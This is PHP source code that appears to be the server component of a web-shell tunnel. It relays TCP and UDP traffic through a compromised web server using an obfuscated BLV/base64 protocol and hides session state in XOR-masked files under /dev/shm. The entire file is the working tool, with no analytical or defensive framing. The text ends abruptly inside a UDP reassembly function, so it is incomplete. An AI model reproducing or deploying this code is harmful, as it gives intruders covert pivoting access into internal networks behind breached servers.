<?php
ini_set("allow_url_fopen", true);
ini_set("allow_url_include", true);
ini_set('always_populate_raw_post_data', -1);
ini_set("output_buffering", "Off");
ini_set("zlib.output_compression", "Off");
ini_set("implicit_flush", "On");
error_reporting(E_ERROR | E_PARSE);
@set_time_limit(0);
@ignore_user_abort(true);

if(version_compare(PHP_VERSION,'5.4.0','>='))@http_response_code(HTTPCODE);

define("MAX_RAW_DATA_SIZE", 1024 * 1024);
define("MAX_STREAM_FRAME_SIZE", 2 * 1024 * 1024);
define("MAX_HTTP_BODY_SIZE", 3 * 1024 * 1024);
define("MAX_REDIRECT_BODY_SIZE", 4 * 1024 * 1024);
define("MAX_READ_BUFFER_SIZE", 1024 * 1024);
define("MAX_READ_SIZE", 1024 * 1024);
define("MAX_UDP_FRAGMENT_SIZE", 65507);
define("MAX_TCP_WRITE_QUEUE_SIZE", 6 * 1024 * 1024);
define("UDP_REASSEMBLY_TTL", 30);
define("MAX_UDP_REASSEMBLY_SETS", 64);
define("MAX_UDP_REASSEMBLY_FRAGMENTS", 4096);
define("MIN_UDP_FRAGMENT_SIZE", intval(ceil(MAX_UDP_FRAGMENT_SIZE / MAX_UDP_REASSEMBLY_FRAGMENTS)));

function blv_decode($data) {
    $data_len = strlen($data);
    $info = array();
    $i = 0;
    while ( $i < $data_len) {
        if ($i + 5 > $data_len) {
            throw new Exception("short BLV item");
        }
        $d = unpack("c1b/N1l", substr($data, $i, 5));
        $b = $d['b'];
        $l = $d['l'] - BLV_L_OFFSET;
        $i += 5;
        if ($l < 0 || $i + $l > $data_len) {
            throw new Exception("invalid BLV length");
        }
        $v = substr($data, $i, $l);
        $i += $l;
        $info[$b] = $v;
    }
    if (isset($info[1]) && isset($info[11])) {
        $decoded = gzuncompress($info[1], MAX_RAW_DATA_SIZE);
        if ($decoded === false) {
            throw new Exception("invalid compressed DATA");
        }
        $info[1] = $decoded;
    }
    return $info;
}

function blv_encode($info, $compressionMode = "optimal", $optimalLimit = 1024) {
    $data = "";
    $info[0] = randstr();
    $info[39] = randstr();
    if (isset($info[11])) {
        unset($info[11]);
    }

    foreach($info as $b => $v) {
        if ($b == 1 && roger_should_compress($compressionMode, $v, $optimalLimit)) {
            $v = gzcompress($v, compression_level($compressionMode, strlen($v)));
            $info[11] = "1";
        }
        $l = strlen($v) + BLV_L_OFFSET;
        $data .= pack("c1N1", $b, $l);
        $data .= $v;
    }
    if (isset($info[11])) {
        $v = $info[11];
        $l = strlen($v) + BLV_L_OFFSET;
        $data .= pack("c1N1", 11, $l);
        $data .= $v;
    }
    return $data;
}

function blv_encode_compact($info, $compressionMode = "optimal", $optimalLimit = 1024) {
    $data = "";
    $dataCompressed = false;

    foreach($info as $b => $v) {
        if ($b == 11) {
            continue;
        }
        if ($b == 1 && strlen($v) == 0) {
            continue;
        }
        if ($b == 1 && roger_should_compress($compressionMode, $v, $optimalLimit)) {
            $v = gzcompress($v, compression_level($compressionMode, strlen($v)));
            $dataCompressed = true;
        }
        $l = strlen($v) + BLV_L_OFFSET;
        $data .= pack("c1N1", $b, $l);
        $data .= $v;
    }

    if ($dataCompressed) {
        $v = "1";
        $l = strlen($v) + BLV_L_OFFSET;
        $data .= pack("c1N1", 11, $l);
        $data .= $v;
    }
    return $data;
}

function roger_stream_frame($info, $compressionMode, $optimalLimit, $en, $de) {
    $payload = rtrim(strtr(base64_encode(blv_encode_compact($info, $compressionMode, $optimalLimit)), $en, $de), "=");
    return sprintf("%08x", strlen($payload)) . $payload;
}

function roger_stream_headers() {
    @set_time_limit(0);
    @ignore_user_abort(true);
    while (ob_get_level() > 0) {
        @ob_end_flush();
    }
    header("Content-Type: application/octet-stream");
    header("Cache-Control: no-cache, no-store");
    header("Pragma: no-cache");
}

function roger_stream_write($info, $compressionMode, $optimalLimit, $en, $de) {
    echo roger_stream_frame($info, $compressionMode, $optimalLimit, $en, $de);
    @ob_flush();
    flush();
}

function compression_level($mode, $data_len) {
    if ($mode == "optimal" || $mode == "smart") return 1;
    if ($data_len <= 8192) return 1;
    if ($data_len <= 65536) return 3;
    return 6;
}

function roger_byte_entropy($data) {
    $len = strlen($data);
    if ($len == 0) {
        return 0.0;
    }
    $counts = array_fill(0, 256, 0);
    for ($i = 0; $i < $len; $i++) {
        $counts[ord($data[$i])] += 1;
    }
    $entropy = 0.0;
    foreach ($counts as $count) {
        if ($count == 0) {
            continue;
        }
        $probability = $count / $len;
        $entropy -= $probability * (log($probability) / log(2));
    }
    return $entropy;
}

function roger_should_compress($mode, $data, $optimalLimit) {
    if ($mode == "smart") {
        if (strlen($data) <= 1024) {
            return false;
        }
        return roger_byte_entropy($data) < 7.5;
    }
    if (strlen($data) <= $optimalLimit) {
        return false;
    }
    return $mode == "optimal" || $mode == "dynamic";
}

function randstr() {
    $rand = '';
    $length = mt_rand(5, 20);
    for ($i = 0; $i < $length; $i++) {
        $rand .= chr(mt_rand(0, 255));
    }
    return $rand;
}

function roger_write_all($socket, $data) {
    $written = 0;
    $length = strlen($data);
    $emptyWrites = 0;
    while ($written < $length) {
        $n = fwrite($socket, substr($data, $written));
        if ($n === false) {
            return false;
        }
        if ($n === 0) {
            $emptyWrites += 1;
            if ($emptyWrites > 300) {
                return false;
            }
            usleep(10000);
            continue;
        }
        $emptyWrites = 0;
        $written += $n;
    }
    return true;
}

function roger_drain_pending_tcp_before_shutdown($socket, $path, $lockfile) {
    $quietPolls = 0;
    for ($i = 0; $i < 10; $i++) {
        usleep(50000);
        $stateLock = roger_lock_acquire($lockfile);
        $writeBuff = roger_file_take_unlocked($path);
        roger_lock_release($stateLock);
        if ($writeBuff == "") {
            $quietPolls++;
            if ($quietPolls >= 2) {
                break;
            }
            continue;
        }
        $quietPolls = 0;
        if (roger_write_all($socket, $writeBuff) === false) {
            return false;
        }
    }
    return true;
}

function roger_state_dir() {
    if (is_dir("/dev/shm") && is_writable("/dev/shm")) {
        return "/dev/shm";
    }
    return sys_get_temp_dir();
}

function roger_new_session_identifier() {
    try {
        return bin2hex(random_bytes(16));
    } catch (Exception $e) {
        return sha1(uniqid("roger-session-", true) . mt_rand());
    }
}

function roger_session_key($mark, $generation) {
    return $generation === "" ? $mark : $mark . "|" . $generation;
}

function roger_state_file($mark, $name, $generation = "") {
    if ($name === "lock") {
        return roger_state_dir() . "/session_" . sha1($mark . "_lock");
    }
    return roger_state_dir() . "/session_" . sha1(roger_session_key($mark, $generation) . "_" . $name);
}

function roger_session_paths($mark, $generation) {
    return array(
        "readfile" => roger_state_file($mark, "read", $generation),
        "eoffile" => roger_state_file($mark, "eof", $generation),
        "runfile" => roger_state_file($mark, "run", $generation),
        "lockfile" => roger_state_file($mark, "lock"),
        "tcpwritefile" => roger_state_file($mark, "tcp_write", $generation),
        "commandfile" => roger_state_file($mark, "command", $generation),
        "peerfile" => roger_state_file($mark, "peer", $generation),
        "shutdownfile" => roger_state_file($mark, "shutdown", $generation),
        "shutdownackfile" => roger_state_file($mark, "shutdown_ack", $generation),
        "remoteeoffile" => roger_state_file($mark, "remote_eof", $generation),
        "remoteeofsentfile" => roger_state_file($mark, "remote_eof_sent", $generation),
        "controlfile" => roger_state_file($mark, "control", $generation),
        "udpwritefile" => roger_state_file($mark, "udp_write", $generation),
        "udppacketfile" => roger_state_file($mark, "udp_packets", $generation),
        "udpinfile" => roger_state_file($mark, "udp_in", $generation),
        "udppeerfile" => roger_state_file($mark, "udp_peer", $generation),
        "udpactivityfile" => roger_state_file($mark, "udp_activity", $generation),
        "settings" => roger_session_key($mark, $generation)
    );
}

function roger_session_registry_file($mark) {
    return roger_state_dir() . "/roger_active_" . sha1($mark);
}

function roger_session_registry_data($path) {
    $raw = roger_file_get($path, "");
    if ($raw === "") return array("mark" => "", "token" => "", "generation" => "");
    $decoded = json_decode($raw, true);
    if (is_array($decoded) && isset($decoded["mark"])) {
        return array(
            "mark" => (string)$decoded["mark"],
            "token" => isset($decoded["token"]) ? (string)$decoded["token"] : "",
            "generation" => isset($decoded["generation"]) ? (string)$decoded["generation"] : ""
        );
    }
    // Backward compatibility for registry files created before reservation tokens.
    return array("mark" => $raw, "token" => "", "generation" => "");
}

function roger_registry_matches($registry, $mark, $generation, $token = null) {
    if ($registry["mark"] !== $mark || $registry["generation"] !== $generation) return false;
    return $token === null || $registry["token"] === $token;
}

function roger_session_files($mark, $generation = "") {
    $names = array("read", "eof", "run", "tcp_write", "command", "peer", "shutdown", "shutdown_ack", "remote_eof", "remote_eof_sent", "control", "udp_write", "udp_packets", "udp_in", "udp_peer", "udp_activity", "settings");
    $files = array();
    foreach ($names as $name) $files[] = roger_state_file($mark, $name, $generation);
    return $files;
}

function roger_clear_session_generation_unlocked($mark, $generation) {
    roger_file_put_bool_unlocked(roger_state_file($mark, "run", $generation), false);
    foreach (roger_session_files($mark, $generation) as $path) roger_file_clear($path);
}

function roger_remove_session_files($mark, $expectedGeneration = null) {
    $admissionLock = roger_lock_acquire(roger_state_dir() . "/roger_admission.lock");
    if ($admissionLock === false) return false;
    $registryPath = roger_session_registry_file($mark);
    $observed = roger_session_registry_data($registryPath);
    if ($observed["mark"] !== $mark || ($expectedGeneration !== null && $observed["generation"] !== $expectedGeneration)) {
        roger_lock_release($admissionLock);
        return false;
    }
    $stateLock = roger_lock_acquire(roger_state_file($mark, "lock"));
    if ($stateLock === false) {
        roger_lock_release($admissionLock);
        return false;
    }
    $registry = roger_session_registry_data($registryPath);
    $matches = $registry["mark"] === $mark && ($expectedGeneration === null || $registry["generation"] === $expectedGeneration);
    if ($matches) {
        roger_clear_session_generation_unlocked($mark, $registry["generation"]);
        roger_file_clear($registryPath);
    }
    roger_lock_release($stateLock);
    roger_lock_release($admissionLock);
    return $matches;
}

function roger_remove_reserved_session_files($mark, $token, $generation = null) {
    $admissionLock = roger_lock_acquire(roger_state_dir() . "/roger_admission.lock");
    if ($admissionLock === false) return false;
    $registryPath = roger_session_registry_file($mark);
    $observed = roger_session_registry_data($registryPath);
    $expectedGeneration = $generation === null ? $observed["generation"] : $generation;
    if (!roger_registry_matches($observed, $mark, $expectedGeneration, $token)) {
        roger_lock_release($admissionLock);
        return false;
    }
    $stateLock = roger_lock_acquire(roger_state_file($mark, "lock"));
    if ($stateLock === false) {
        roger_lock_release($admissionLock);
        return false;
    }
    $registry = roger_session_registry_data($registryPath);
    $matches = roger_registry_matches($registry, $mark, $expectedGeneration, $token);
    if ($matches) {
        roger_clear_session_generation_unlocked($mark, $expectedGeneration);
        roger_file_clear($registryPath);
    }
    roger_lock_release($stateLock);
    roger_lock_release($admissionLock);
    return $matches;
}

function roger_cleanup_expired_candidate_locked($path, $observedRegistry, $now, $idleTimeout) {
    $mark = $observedRegistry["mark"];
    if ($mark === "") {
        roger_file_clear($path);
        return false;
    }
    $stateLock = roger_lock_acquire(roger_state_file($mark, "lock"));
    if ($stateLock === false) return false;
    $current = roger_session_registry_data($path);
    clearstatcache(true, $path);
    $currentMtime = @filemtime($path);
    $expired = roger_registry_matches($current, $mark, $observedRegistry["generation"], $observedRegistry["token"])
            && $currentMtime !== false && $now - $currentMtime > $idleTimeout;
    if ($expired) {
        roger_clear_session_generation_unlocked($mark, $current["generation"]);
        roger_file_clear($path);
    }
    roger_lock_release($stateLock);
    return $expired;
}

function roger_cleanup_expired_sessions_locked($idleTimeout) {
    if ($idleTimeout <= 0) return;
    $now = time();
    foreach (glob(roger_state_dir() . "/roger_active_*") ?: array() as $path) {
        clearstatcache(true, $path);
        $observedMtime = @filemtime($path);
        if ($observedMtime === false || $now - $observedMtime <= $idleTimeout) continue;
        $registry = roger_session_registry_data($path);
        roger_cleanup_expired_candidate_locked($path, $registry, $now, $idleTimeout);
    }
}

function roger_cleanup_expired_sessions($idleTimeout) {
    if ($idleTimeout <= 0) return;
    $admissionLock = roger_lock_acquire(roger_state_dir() . "/roger_admission.lock");
    if ($admissionLock === false) return;
    roger_cleanup_expired_sessions_locked($idleTimeout);
    roger_lock_release($admissionLock);
}

function roger_touch_session($mark, $generation) {
    $path = roger_session_registry_file($mark);
    $observed = roger_session_registry_data($path);
    if (!roger_registry_matches($observed, $mark, $generation)) return false;
    $stateLock = roger_lock_acquire(roger_state_file($mark, "lock"));
    if ($stateLock === false) return false;
    $registry = roger_session_registry_data($path);
    $matches = roger_registry_matches($registry, $mark, $generation);
    if ($matches && file_exists($path)) @touch($path);
    roger_lock_release($stateLock);
    return $matches;
}

function roger_reserve_session($mark, $maxSessions, $idleTimeout) {
    $admissionLock = roger_lock_acquire(roger_state_dir() . "/roger_admission.lock");
    if ($admissionLock === false) return false;
    roger_cleanup_expired_sessions_locked($idleTimeout);
    $path = roger_session_registry_file($mark);
    $sessions = glob(roger_state_dir() . "/roger_active_*") ?: array();
    $stateLock = roger_lock_acquire(roger_state_file($mark, "lock"));
    if ($stateLock === false) {
        roger_lock_release($admissionLock);
        return false;
    }
    $registry = roger_session_registry_data($path);
    $ok = $registry["mark"] === "" && $maxSessions > 0 && count($sessions) < $maxSessions;
    $reservation = false;
    if ($ok) {
        $token = roger_new_session_identifier();
        $generation = roger_new_session_identifier();
        $reservation = array("token" => $token, "generation" => $generation);
        roger_file_put($path, json_encode(array("mark" => $mark, "token" => $token, "generation" => $generation)));
    }
    roger_lock_release($stateLock);
    roger_lock_release($admissionLock);
    return $reservation;
}

function roger_lock_acquire($path) {
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return false;
    }
    if (!flock($fp, LOCK_EX)) {
        fclose($fp);
        return false;
    }
    return $fp;
}

function roger_lock_release($fp) {
    if ($fp !== false) {
        flock($fp, LOCK_UN);
        fclose($fp);
    }
}

function roger_file_xor($path, $data, $offset = 0) {
    if ($data === "") {
        return "";
    }
    $key = sha1("roger-state|" . $path, true);
    $blockSize = 20;
    $counter = intval(floor($offset / $blockSize));
    $skip = $offset % $blockSize;
    $stream = "";
    while (strlen($stream) < strlen($data) + $skip) {
        $stream .= sha1($key . pack("N", $counter), true);
        $counter++;
    }
    return $data ^ substr($stream, $skip, strlen($data));
}

function roger_file_append($path, $data) {
    if ($data === "") {
        return;
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return;
    }
    if (flock($fp, LOCK_EX)) {
        fseek($fp, 0, SEEK_END);
        $offset = ftell($fp);
        fwrite($fp, roger_file_xor($path, $data, $offset));
        fflush($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
}

function roger_file_append_unlocked($path, $data) {
    if ($data === "") {
        return;
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return;
    }
    fseek($fp, 0, SEEK_END);
    $offset = ftell($fp);
    fwrite($fp, roger_file_xor($path, $data, $offset));
    fflush($fp);
    fclose($fp);
}

function roger_file_size_unlocked($path) {
    clearstatcache(true, $path);
    $size = @filesize($path);
    return $size === false ? 0 : max(0, intval($size));
}

function roger_file_remaining_capacity_unlocked($path, $limit, $pending = 0) {
    if ($limit <= 0) {
        return 0;
    }
    return max(0, $limit - roger_file_size_unlocked($path) - max(0, intval($pending)));
}

function roger_file_append_limit_unlocked($path, $data, $limit) {
    $remaining = roger_file_remaining_capacity_unlocked($path, $limit);
    if ($remaining <= 0 || $data === "") {
        return 0;
    }
    $chunk = substr($data, 0, $remaining);
    roger_file_append_unlocked($path, $chunk);
    return strlen($chunk);
}

function roger_file_append_bounded_unlocked($path, $data, $limit) {
    if ($data === "") {
        return true;
    }
    if ($limit <= 0 || strlen($data) > roger_file_remaining_capacity_unlocked($path, $limit)) {
        return false;
    }
    roger_file_append_unlocked($path, $data);
    return true;
}

function roger_read_tcp_bounded($socket, $readfile, $lockfile, $readSize, $maxQueued) {
    $readBuff = "";
    while (true) {
        $stateLock = roger_lock_acquire($lockfile);
        if ($stateLock === false) {
            return false;
        }
        $remaining = roger_file_remaining_capacity_unlocked($readfile, $maxQueued, strlen($readBuff));
        roger_lock_release($stateLock);
        if ($remaining <= 0) {
            break;
        }
        $chunk = fread($socket, min($readSize, $remaining));
        if ($chunk === false) {
            return false;
        }
        if ($chunk === "") {
            break;
        }
        $readBuff .= $chunk;
    }
    return $readBuff;
}

function roger_file_take($path) {
    if (!file_exists($path)) {
        return "";
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return "";
    }
    $data = "";
    if (flock($fp, LOCK_EX)) {
        $stored = stream_get_contents($fp);
        if ($stored !== false) {
            $data = roger_file_xor($path, $stored, 0);
        }
        ftruncate($fp, 0);
        rewind($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $data;
}

function roger_file_take_unlocked($path) {
    if (!file_exists($path)) {
        return "";
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return "";
    }
    $stored = stream_get_contents($fp);
    $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
    ftruncate($fp, 0);
    rewind($fp);
    fclose($fp);
    return $data;
}

function roger_file_take_limit($path, $limit) {
    if (!file_exists($path)) {
        return "";
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return "";
    }
    $taken = "";
    if (flock($fp, LOCK_EX)) {
        $stored = stream_get_contents($fp);
        $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
        $taken = substr($data, 0, $limit);
        $rest = substr($data, strlen($taken));
        ftruncate($fp, 0);
        rewind($fp);
        if ($rest !== "") {
            fwrite($fp, roger_file_xor($path, $rest, 0));
        }
        fflush($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $taken;
}

function roger_file_take_limit_unlocked($path, $limit) {
    if (!file_exists($path)) {
        return "";
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return "";
    }
    $stored = stream_get_contents($fp);
    $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
    $taken = substr($data, 0, $limit);
    $rest = substr($data, strlen($taken));
    ftruncate($fp, 0);
    rewind($fp);
    if ($rest !== "") {
        fwrite($fp, roger_file_xor($path, $rest, 0));
    }
    fflush($fp);
    fclose($fp);
    return $taken;
}

function roger_file_clear($path) {
    if (file_exists($path)) {
        @unlink($path);
    }
}

function roger_file_put($path, $data) {
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return;
    }
    if (flock($fp, LOCK_EX)) {
        ftruncate($fp, 0);
        rewind($fp);
        fwrite($fp, roger_file_xor($path, $data, 0));
        fflush($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
}

function roger_file_put_unlocked($path, $data) {
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return;
    }
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, roger_file_xor($path, $data, 0));
    fflush($fp);
    fclose($fp);
}

function roger_file_get($path, $default = "") {
    if (!file_exists($path)) {
        return $default;
    }
    $fp = fopen($path, "rb");
    if ($fp === false) {
        return $default;
    }
    $data = $default;
    if (flock($fp, LOCK_SH)) {
        $read = stream_get_contents($fp);
        if ($read !== false) {
            $data = roger_file_xor($path, $read, 0);
        }
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $data;
}

function roger_file_get_unlocked($path, $default = "") {
    if (!file_exists($path)) {
        return $default;
    }
    $fp = fopen($path, "rb");
    if ($fp === false) {
        return $default;
    }
    $read = stream_get_contents($fp);
    fclose($fp);
    return $read !== false ? roger_file_xor($path, $read, 0) : $default;
}

function roger_file_bool($path, $default = false) {
    return roger_file_get($path, $default ? "1" : "0") === "1";
}

function roger_file_bool_unlocked($path, $default = false) {
    return roger_file_get_unlocked($path, $default ? "1" : "0") === "1";
}

function roger_file_put_bool($path, $value) {
    roger_file_put($path, $value ? "1" : "0");
}

function roger_file_put_bool_unlocked($path, $value) {
    roger_file_put_unlocked($path, $value ? "1" : "0");
}

function roger_file_take_bool($path) {
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return false;
    }
    $value = false;
    if (flock($fp, LOCK_EX)) {
        $stored = stream_get_contents($fp);
        $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
        $value = $data === "1";
        ftruncate($fp, 0);
        rewind($fp);
        fwrite($fp, roger_file_xor($path, "0", 0));
        fflush($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $value;
}

function roger_file_take_bool_unlocked($path) {
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return false;
    }
    $stored = stream_get_contents($fp);
    $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
    $value = $data === "1";
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, roger_file_xor($path, "0", 0));
    fflush($fp);
    fclose($fp);
    return $value;
}

function roger_control_state($path) {
    $stored = roger_file_get($path, "");
    $state = $stored !== "" ? @unserialize($stored) : array();
    if (!is_array($state)) {
        $state = array();
    }
    return array(
        "run" => isset($state["run"]) ? (bool)$state["run"] : false,
        "command" => isset($state["command"]) ? $state["command"] : "",
        "peer" => isset($state["peer"]) ? $state["peer"] : "",
        "remote_eof" => isset($state["remote_eof"]) ? (bool)$state["remote_eof"] : false,
        "remote_eof_sent" => isset($state["remote_eof_sent"]) ? (bool)$state["remote_eof_sent"] : false,
        "halfclose" => isset($state["halfclose"]) ? (bool)$state["halfclose"] : false,
    );
}

function roger_control_state_unlocked($path) {
    $stored = roger_file_get_unlocked($path, "");
    $state = $stored !== "" ? @unserialize($stored) : array();
    if (!is_array($state)) {
        $state = array();
    }
    return array(
        "run" => isset($state["run"]) ? (bool)$state["run"] : false,
        "command" => isset($state["command"]) ? $state["command"] : "",
        "peer" => isset($state["peer"]) ? $state["peer"] : "",
        "remote_eof" => isset($state["remote_eof"]) ? (bool)$state["remote_eof"] : false,
        "remote_eof_sent" => isset($state["remote_eof_sent"]) ? (bool)$state["remote_eof_sent"] : false,
        "halfclose" => isset($state["halfclose"]) ? (bool)$state["halfclose"] : false,
    );
}

function roger_control_save($path, $run, $command, $peer, $remoteEof, $remoteEofSent, $halfClose = false) {
    roger_file_put($path, serialize(array(
        "run" => (bool)$run,
        "command" => $command,
        "peer" => $peer,
        "remote_eof" => (bool)$remoteEof,
        "remote_eof_sent" => (bool)$remoteEofSent,
        "halfclose" => (bool)$halfClose,
    )));
}

function roger_control_save_unlocked($path, $run, $command, $peer, $remoteEof, $remoteEofSent, $halfClose = false) {
    roger_file_put_unlocked($path, serialize(array(
        "run" => (bool)$run,
        "command" => $command,
        "peer" => $peer,
        "remote_eof" => (bool)$remoteEof,
        "remote_eof_sent" => (bool)$remoteEofSent,
        "halfclose" => (bool)$halfClose,
    )));
}

function roger_control_update($path, $updates) {
    $state = roger_control_state($path);
    foreach ($updates as $key => $value) {
        $state[$key] = $value;
    }
    roger_control_save($path, $state["run"], $state["command"], $state["peer"], $state["remote_eof"], $state["remote_eof_sent"], $state["halfclose"]);
}

function roger_control_update_unlocked($path, $updates) {
    $state = roger_control_state_unlocked($path);
    foreach ($updates as $key => $value) {
        $state[$key] = $value;
    }
    roger_control_save_unlocked($path, $state["run"], $state["command"], $state["peer"], $state["remote_eof"], $state["remote_eof_sent"], $state["halfclose"]);
}

function roger_udp_queue_pack($data, $meta, $peer) {
    return pack("nnN", strlen($peer), strlen($meta), strlen($data)) . $peer . $meta . $data;
}

function roger_udp_queue_unpack($record) {
    if (strlen($record) < 8) {
        return null;
    }
    $h = unpack("npeer/nmeta/Ndata", substr($record, 0, 8));
    $offset = 8;
    $peer = substr($record, $offset, $h["peer"]);
    $offset += $h["peer"];
    $meta = substr($record, $offset, $h["meta"]);
    $offset += $h["meta"];
    $data = substr($record, $offset, $h["data"]);
    return array("data" => $data, "meta" => $meta, "peer" => $peer);
}

function roger_udp_queue_append($path, $data, $meta, $peer) {
    $record = roger_udp_queue_pack($data, $meta, $peer);
    roger_file_append($path, $record);
}

function roger_udp_queue_take($path) {
    if (!file_exists($path)) {
        return null;
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return null;
    }
    $packet = null;
    if (flock($fp, LOCK_EX)) {
        $stored = stream_get_contents($fp);
        $data = $stored !== false ? roger_file_xor($path, $stored, 0) : false;
        if ($data !== false && strlen($data) >= 8) {
            $h = unpack("npeer/nmeta/Ndata", substr($data, 0, 8));
            $recordLen = 8 + $h["peer"] + $h["meta"] + $h["data"];
            if (strlen($data) >= $recordLen) {
                $packet = roger_udp_queue_unpack(substr($data, 0, $recordLen));
                $rest = substr($data, $recordLen);
                ftruncate($fp, 0);
                rewind($fp);
                if ($rest !== "") {
                    fwrite($fp, roger_file_xor($path, $rest, 0));
                }
                fflush($fp);
            }
        }
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $packet;
}

function roger_udp_queue_take_unlocked($path) {
    if (!file_exists($path)) {
        return null;
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return null;
    }
    $stored = stream_get_contents($fp);
    $data = $stored !== false ? roger_file_xor($path, $stored, 0) : false;
    $packet = null;
    if ($data !== false && strlen($data) >= 8) {
        $h = unpack("npeer/nmeta/Ndata", substr($data, 0, 8));
        $recordLen = 8 + $h["peer"] + $h["meta"] + $h["data"];
        if (strlen($data) >= $recordLen) {
            $packet = roger_udp_queue_unpack(substr($data, 0, $recordLen));
            $rest = substr($data, $recordLen);
            ftruncate($fp, 0);
            rewind($fp);
            if ($rest !== "") {
                fwrite($fp, roger_file_xor($path, $rest, 0));
            }
            fflush($fp);
        }
    }
    fclose($fp);
    return $packet;
}

function roger_udp_queue_peek($path) {
    if (!file_exists($path)) {
        return null;
    }
    $fp = fopen($path, "rb");
    if ($fp === false) {
        return null;
    }
    $packet = null;
    if (flock($fp, LOCK_SH)) {
        $stored = stream_get_contents($fp);
        $data = $stored !== false ? roger_file_xor($path, $stored, 0) : "";
        $header = substr($data, 0, 8);
        if ($header !== false && strlen($header) == 8) {
            $h = unpack("npeer/nmeta/Ndata", $header);
            $bodyLen = $h["peer"] + $h["meta"] + $h["data"];
            $body = $bodyLen > 0 ? substr($data, 8, $bodyLen) : "";
            if (strlen($body) == $bodyLen) {
                $packet = roger_udp_queue_unpack($header . $body);
            }
        }
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $packet;
}

function roger_udp_queue_peek_unlocked($path) {
    if (!file_exists($path)) {
        return null;
    }
    $data = roger_file_get_unlocked($path, "");
    $packet = null;
    $header = substr($data, 0, 8);
    if ($header !== false && strlen($header) == 8) {
        $h = unpack("npeer/nmeta/Ndata", $header);
        $bodyLen = $h["peer"] + $h["meta"] + $h["data"];
        $body = $bodyLen > 0 ? substr($data, 8, $bodyLen) : "";
        if (strlen($body) == $bodyLen) {
            $packet = roger_udp_queue_unpack($header . $body);
        }
    }
    return $packet;
}

function roger_udp_queue_trim($path, $maxBytes) {
    clearstatcache(true, $path);
    while (file_exists($path) && filesize($path) > $maxBytes) {
        if (roger_udp_queue_take($path) === null) {
            break;
        }
        clearstatcache(true, $path);
    }
}

function roger_udp_queue_trim_unlocked($path, $maxBytes) {
    clearstatcache(true, $path);
    while (file_exists($path) && filesize($path) > $maxBytes) {
        if (roger_udp_queue_take_unlocked($path) === null) {
            break;
        }
        clearstatcache(true, $path);
    }
}

function roger_udp_reassemble_file($path, $data, $meta) {
    if ($meta == "") {
        return array(true, $data);
    }
    $fp = fopen($path, "c+b");
    if ($fp === false) {
        return array(false, "");
    }
    $result = array(false, "");
    if (flock($fp, LOCK_EX)) {
        $encrypted = stream_get_contents($fp);
        $stored = $encrypted !== false ? roger_file_xor($path, $encrypted, 0) : "";
        $buffers = $stored !== "" ? @unserialize($stored) : array();
        if (!is_array($buffers)) {
            $buffers = array();
        }
        $result = roger_udp_reassemble_fragment($buffers, $data, $meta);
        ftruncate($fp, 0);
        rewind($fp);
        fwrite($fp, roger_file_xor($path, serialize($buffers), 0));
        fflush($fp);
        flock($fp, LOCK_UN);
    }
    fclose($fp);
    return $result;
}

function roger_udp_reassemble_file_unlocked($path, $data, $meta) {
    if ($meta == "") {
        return array(true, $data);
    }
    $stored = roger_file_get_unlocked($path, "");
    $buffers = $stored !== "" ? @unserialize($stored) : array();
    if (!is_array($buffers)) {
        $buffers = array();
    }
    $result = roger_udp_reassemble_fragment($buffers, $data, $meta);
    roger_file_put_unlocked($path, serialize($buffers));
    return $result;
}

function roger_format_peer($host, $port) {
    $host = trim($host);
    if (strpos($host, ":") !== false && substr($host, 0, 1) !== "[") {
        $host = "[" . $host . "]";
    }
    return $host . ":" . $port;
}

function roger_split_peer($peer) {
    $pos = strrpos($peer, ":");
    if ($pos === false) {
        return array("", "");
    }
    $host = substr($peer, 0, $pos);
    if (strlen($host) >= 2 && substr($host, 0, 1) === "[" && substr($host, -1) === "]") {
        $host = substr($host, 1, -1);
    }
    return array($host, substr($peer, $pos + 1));
}

function roger_udp_fragment_payload($data, $udpFragSize) {
    if ($udpFragSize < MIN_UDP_FRAGMENT_SIZE) {
        $udpFragSize = MIN_UDP_FRAGMENT_SIZE;
    }
    if (strlen($data) <= $udpFragSize) {
        return array(array("meta" => "", "data" => $data));
    }
    $count = max(1, intval(ceil(strlen($data) / $udpFragSize)));
    $id = mt_rand(0, 0xffffffff);
    $fragments = array();
    for ($i = 0; $i < $count; $i++) {
        $chunk = substr($data, $i * $udpFragSize, $udpFragSize);
        $fragments[] = array("meta" => pack("NnnN", $id, $i, $count, strlen($data)), "data" => $chunk);
    }
    return $fragments;
}

function roger_udp_reassemble_fragment(&$buffers, $data, $meta) {
    $now = time();
    foreach ($buffers as $buffer_id => $entry) {
        if (isset($entry["created"]) && $now - intval($entry["created"]) > UDP_REASSEMBLY_TTL) {
            unset($buffers[$buffer_id]);
        }
    }
    if ($meta == "") {
        return array(true, $data);
    }
    if (strlen($meta) != 12) {
        return array(false, "");
    }
    $h = unpack("Nid/nindex/ncount/Ntotal", $meta);
